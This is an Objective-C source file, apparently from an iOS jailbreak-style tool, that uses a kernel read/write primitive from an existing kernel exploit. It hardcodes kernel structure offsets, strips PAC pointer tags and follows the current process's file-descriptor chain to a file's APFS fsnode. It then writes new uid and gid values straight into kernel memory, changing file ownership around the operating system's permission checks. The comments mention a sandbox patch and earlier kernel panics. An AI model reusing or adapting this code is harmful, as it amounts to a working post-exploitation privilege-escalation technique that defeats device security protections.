//
//  XFKernel.m
//  xattrfix27
//

#import "XFKernel.h"
#import "XFLog.h"

#import "terminus/krw/krw.h"

#import <errno.h>
#import <fcntl.h>
#import <stddef.h>
#import <string.h>
#import <sys/stat.h>
#import <unistd.h>

// apfs_fsnode, verbatim from lara/kexploit/pe/apfs.m. Only uid, gid and mode
// are ever touched, but the whole layout is kept so offsetof() stays correct.
struct apfs_fsnode {
    uint8_t             type;
    uint8_t             _type_pad[7];
    uint64_t            ino;

    union {
        uint64_t        jhash_prev;
        struct {
            uint32_t    _jhash_prev_lo;
            uint16_t    xattr_count;
            uint16_t    xattr_flags;
        };
    };

    uint64_t            jhash_next;

    union {
        uint64_t        parent_ino_or_owner_vnode;
        struct {
            uint32_t    parent_ino_lo;
            uint16_t    parent_sub;
            uint16_t    _parent_pad;
        };
    };

    uint32_t            nstream_id;

    union {
        uint32_t        internal_flags;
        struct {
            uint8_t     reclaim_flag;
            uint8_t     busy_flag;
            uint16_t    internal_flags_hi;
        };
    };

    void                *jhash_gate;

    union {
        uint64_t        internal_link;
        struct {
            uint8_t     _link_base;
            uint8_t     snap_rename_flag;
            uint16_t    _link_pad;
            uint32_t    snap_mount_state;
        };
    };

    uint64_t            graft_state;
    uint64_t            snap_state;
    uint64_t            fake_getattr_data;
    uint64_t            mnomap_data;
    uint64_t            cleanup_data;

    union {
        uint64_t        crypto_state;
        struct {
            uint8_t     _crypto_base;
            uint8_t     crypto_class;
            uint8_t     crypto_flags;
            uint8_t     _crypto_pad;
            uint32_t    crypto_extra;
        };
    };

    uint32_t            bsd_flags;
    uint32_t            gen_flags;
    uint64_t            mmap_state;
    uid_t               uid;
    gid_t               gid;
    uint16_t            mode;
    uint16_t            open_refcnt;
    uint32_t            ino_flags_ext;
    uint64_t            raw_enc_data;
};

// Kernel offsets, from lara's kexploit/offsets.m 26.0+ block, which 27.0-27.2
// uses unchanged. Validated at runtime against stat(2) before any write.
static const uint32_t kOffProcPFd = 0xd0;
static const uint32_t kOffFiledescFdOfiles = 0x28;
static const uint32_t kOffFiledescFdCdir = 0x48;
static const uint32_t kOffFileprocFpGlob = 0x10;
static const uint32_t kOffFileglobFgData = 0x38;
static const uint32_t kOffVnodeVData = 0xe0;

static BOOL gSessionReady;
static uint64_t gSelfProc;
static NSString *gSessionNote;
/// How the allproc walk ended, so a failure on a new build is diagnosable
/// instead of just "not found".
static NSString *gWalkNote;

static uint64_t PACStrip(uint64_t raw) {
    // XPACD, i.e. strip PAC using the CPU's own address-width/tag configuration
    // instead of a fixed mask. A fixed 39-bit mask is wrong here: the tagged
    // form of a kernel pointer on this build is 0xfbfffe29e17dd540, and
    // masking that to 39 bits yields 0x29e17dd540, which no longer looks like
    // a kernel address at all. Terminus' sandbox walk uses exactly this
    // instruction, and it decodes in arm64 as well as arm64e.
    register uint64_t address __asm__("x0") = raw;
    __asm__(".long 0xdac147e0" : "+r"(address));
    return address;
}

static BOOL IsKernelPointer(uint64_t value) {
    // Test the untagged form. A stored pointer may still carry its tag in the
    // top byte (0xfbff… rather than 0xfffffe…), so a bare range compare rejects
    // every valid one; OR-ing the tag nibble away and then range-checking is
    // what Terminus does, and the low bytes are unaffected by the tag so
    // arithmetic on the pointer keeps working.
    const uint64_t untagged = value | 0x0f00000000000000ULL;
    return untagged >= 0xfffffe0000000000ULL && untagged < 0xfffffffffffff000ULL;
}

/// Every kernel read is bracketed in the log. If the transport panics inside
/// one of them, the last two lines on disk name the exact address and width, and
/// the missing "ok" line proves it died during that call rather than after it.
static BOOL KRead32(uint64_t address, uint32_t *out) {
    XFLogMarker(@"kread32 0x%llx …", (unsigned long long)address);
    uint32_t value = 0;
    if (krw_kreadbuf(address, &value, sizeof value) != 0) {
        XFLogMarker(@"kread32 0x%llx FAILED: %@", (unsigned long long)address,
                    krw_last_error());
        return NO;
    }
    XFLogLine(@"kread32 0x%llx ok = 0x%x", (unsigned long long)address, value);
    *out = value;
    return YES;
}

static BOOL KRead64(uint64_t address, uint64_t *out) {
    XFLogMarker(@"kread64 0x%llx …", (unsigned long long)address);
    uint64_t value = 0;
    if (krw_kreadbuf(address, &value, sizeof value) != 0) {
        XFLogMarker(@"kread64 0x%llx FAILED: %@", (unsigned long long)address,
                    krw_last_error());
        return NO;
    }
    XFLogLine(@"kread64 0x%llx ok = 0x%llx", (unsigned long long)address,
              (unsigned long long)value);
    *out = value;
    return YES;
}

/// 32-bit store, read-modify-write so the neighbouring field survives. Goes
/// through the session's checked buffer write: on a socket carrier this is a
/// plain copy, never a zero-then-max composition.
static BOOL KWrite32(uint64_t address, uint32_t value) {
    uint64_t aligned = address & ~7ULL;
    uint32_t offset = (uint32_t)(address - aligned);
    uint64_t word = 0;
    if (!KRead64(aligned, &word)) return NO;

    uint8_t bytes[8];
    memcpy(bytes, &word, 8);
    memcpy(bytes + offset, &value, sizeof value);
    XFLogMarker(@"kwrite32 0x%llx = 0x%x (was 0x%llx) …",
                (unsigned long long)address, value,
                (unsigned long long)word);
    if (krw_kwritebuf(aligned, bytes, sizeof bytes) != 0) {
        XFLogMarker(@"kwrite32 0x%llx FAILED: %@", (unsigned long long)address,
                    krw_last_error());
        return NO;
    }
    XFLogLine(@"kwrite32 0x%llx wrote", (unsigned long long)address);

    uint64_t check = 0;
    if (!KRead64(aligned, &check)) return NO;
    uint32_t readback = 0;
    memcpy(&readback, ((uint8_t *)&check) + offset, sizeof readback);
    return readback == value;
}

/// Mirrors lara's getvnodefor(): fd -> fileproc -> fp_glob -> fg_data.
static uint64_t VnodeForPath(const char *path) {
    uint64_t proc = gSelfProc;
    if (!proc || !IsKernelPointer(proc)) return 0;

    int fd = open(path, O_RDONLY);
    if (fd < 0) {
        // Directories reachable only through x permission still resolve via
        // the cwd vnode, and cwd is restored immediately afterwards.
        char saved[PATH_MAX];
        BOOL haveSaved = getcwd(saved, sizeof saved) != NULL;
        if (chdir(path) != 0) return 0;
        uint64_t filedesc = 0;
        BOOL ok = KRead64(proc + kOffProcPFd, &filedesc);
        uint64_t vnode = 0;
        ok = ok && KRead64(PACStrip(filedesc) + kOffFiledescFdCdir, &vnode);
        vnode = PACStrip(vnode);
        if (haveSaved) chdir(saved);
        return ok && IsKernelPointer(vnode) ? vnode : 0;
    }

    // Two dereferences, not one: proc + kOffProcPFd is the filedesc, and the
    // fd table pointer lives inside it. Adding both offsets to proc reads
    // proc + 0xf8, which is not the table - that misread is what made the
    // next hop a garbage pointer and took the kernel down at the following
    // read.
    uint64_t filedesc = 0;
    if (!KRead64(proc + kOffProcPFd, &filedesc)) { close(fd); return 0; }
    filedesc = PACStrip(filedesc);
    if (!IsKernelPointer(filedesc)) { close(fd); return 0; }

    uint64_t table = 0;
    if (!KRead64(filedesc + kOffFiledescFdOfiles, &table)) {
        close(fd);
        return 0;
    }
    table = PACStrip(table);
    if (!IsKernelPointer(table)) { close(fd); return 0; }

    uint64_t fileproc = 0;
    if (!KRead64(table + 8ULL * (uint64_t)fd, &fileproc) || !fileproc) {
        close(fd);
        return 0;
    }

    uint64_t fpglob = 0;
    if (!KRead64(fileproc + kOffFileprocFpGlob, &fpglob)) { close(fd); return 0; }
    fpglob = PACStrip(fpglob);
    if (!IsKernelPointer(fpglob)) { close(fd); return 0; }

    uint64_t vnode = 0;
    if (!KRead64(fpglob + kOffFileglobFgData, &vnode)) { close(fd); return 0; }
    close(fd);
    vnode = PACStrip(vnode);
    return IsKernelPointer(vnode) ? vnode : 0;
}

static uint64_t FsNodeForPath(const char *path) {
    uint64_t vnode = VnodeForPath(path);
    if (!vnode) return 0;
    uint64_t fsnode = 0;
    if (!KRead64(vnode + kOffVnodeVData, &fsnode)) return 0;
    fsnode = PACStrip(fsnode);
    return IsKernelPointer(fsnode) ? fsnode : 0;
}

NSString *XFKernelDescribeSession(void) {
    KRWInfo info = krw_info();
    KRWProcessLayout layout;
    BOOL haveLayout = krw_process_layout(&layout);
    return [NSString stringWithFormat:
        @"session krw=%d chown=%d slide=0x%llx caps=0x%llx self_proc=0x%llx "
        @"layout=%d allproc=0x%llx pd@0x%x",
        krw_is_ready() ? 1 : 0, gSessionReady ? 1 : 0,
        (unsigned long long)info.kernelSlide,
        (unsigned long long)info.capabilities,
        (unsigned long long)gSelfProc, haveLayout ? 1 : 0,
        haveLayout ? (unsigned long long)layout.allproc : 0ULL,
        haveLayout ? layout.procPidOffset : 0];
}

NSString *XFKernelBeginChown(uint64_t selfProc) {
    gSessionReady = NO;
    gSelfProc = 0;
    gSessionNote = nil;
    gWalkNote = nil;

    XFLogMarker(@"chown: begin");
    if (!krw_is_ready()) {
        gSessionNote = @"no live KRW session";
        XFLogMarker(@"chown: %@", gSessionNote);
        return gSessionNote;
    }

    // A checked non-zero store is the whole point: the uid is neither zero nor
    // unsigned-max, so a carrier that can only compose zero + max would have to
    // blank the field first. Refuse rather than risk a live vnode with uid 0.
    KRWInfo info = krw_info();
    BOOL canWrite = (info.capabilities & KRWCapabilityArbitraryMappedWrite) ||
                    (info.capabilities & KRWCapabilityExactRelayRestore);
    if (!canWrite) {
        gSessionNote = [NSString stringWithFormat:
            @"carrier has no checked non-zero write (caps=0x%llx)",
            (unsigned long long)info.capabilities];
        return gSessionNote;
    }

    KRWProcessLayout layout;
    if (!krw_process_layout(&layout) || !layout.allproc) {
        gSessionNote = @"patchfinder did not produce a process layout";
        return gSessionNote;
    }

    // The proc comes from the line Terminus prints while it walks allproc for
    // the sandbox patch. Re-walking allproc here is what panicked this device:
    // that walk is roughly a hundred socket reads, and each one drives the ANE
    // queue. Starting from Terminus' own answer makes the whole chown pass a
    // single verification read plus the fd chain below.
    if (!selfProc || !IsKernelPointer(selfProc)) {
        gSessionNote = @"Terminus did not report our own proc this run";
        return gSessionNote;
    }

    // One read to prove the address really is our proc before anything is
    // written through it.
    uint32_t pidAtProc = 0;
    if (!KRead32(selfProc + layout.procPidOffset, &pidAtProc) ||
        (int32_t)pidAtProc != getpid()) {
        gSessionNote = [NSString stringWithFormat:
            @"proc 0x%llx does not carry our pid %d (read %d)",
            (unsigned long long)selfProc, getpid(), (int32_t)pidAtProc];
        return gSessionNote;
    }
    gSelfProc = selfProc;
    gWalkNote = [NSString stringWithFormat:@"proc 0x%llx pid %d (from Terminus)",
                 (unsigned long long)selfProc, getpid()];

    gSessionReady = YES;
    return nil;
}

int XFKernelOwnPath(const char *path, uid_t uid, gid_t gid,
                    NSString *_Nullable *_Nullable detail) {
    if (!gSessionReady) {
        if (detail) *detail = gSessionNote ?: @"chown pass was not armed";
        return -1;
    }

    XFLogMarker(@"chown: resolve fsnode for %s", path);
    uint64_t fsnode = FsNodeForPath(path);
    if (!fsnode) {
        if (detail) *detail = [NSString stringWithFormat:
            @"vnode/fsnode unresolved for %s", path];
        return -1;
    }

    // Layout guard: the kernel's uid must agree with stat(2). A mismatch means
    // the struct offset is wrong and the write would land in another field.
    struct stat before;
    uint32_t kernelUid = 0;
    if (stat(path, &before) != 0 || !KRead32(fsnode + offsetof(struct apfs_fsnode, uid),
                                             &kernelUid)) {
        if (detail) *detail = [NSString stringWithFormat:
            @"could not cross-check %s", path];
        return -1;
    }
    if (kernelUid != before.st_uid) {
        if (detail) *detail = [NSString stringWithFormat:
            @"layout mismatch on %s (stat uid=%u, kernel uid=%u) — refusing to write",
            path, before.st_uid, kernelUid];
        return -1;
    }

    XFLogMarker(@"chown: guard passed, writing uid/gid on %s", path);
    BOOL ok = KWrite32(fsnode + offsetof(struct apfs_fsnode, uid), uid);
    ok = ok && KWrite32(fsnode + offsetof(struct apfs_fsnode, gid), gid);
    XFLogMarker(@"chown: writes %@ for %s", ok ? @"ok" : @"failed", path);

    sync();
    sync();
    sync();

    struct stat after;
    if (stat(path, &after) != 0) {
        if (detail) *detail = [NSString stringWithFormat:
            @"stat failed after write on %s", path];
        return -1;
    }
    if (!ok || after.st_uid != uid || after.st_gid != gid) {
        if (detail) *detail = [NSString stringWithFormat:
            @"write did not take on %s (want %u/%u, got %u/%u)",
            path, uid, gid, after.st_uid, after.st_gid];
        return -1;
    }

    if (detail) *detail = [NSString stringWithFormat:
        @"%s: %u/%u -> %u/%u", path, before.st_uid, before.st_gid,
        after.st_uid, after.st_gid];
    return 0;
}
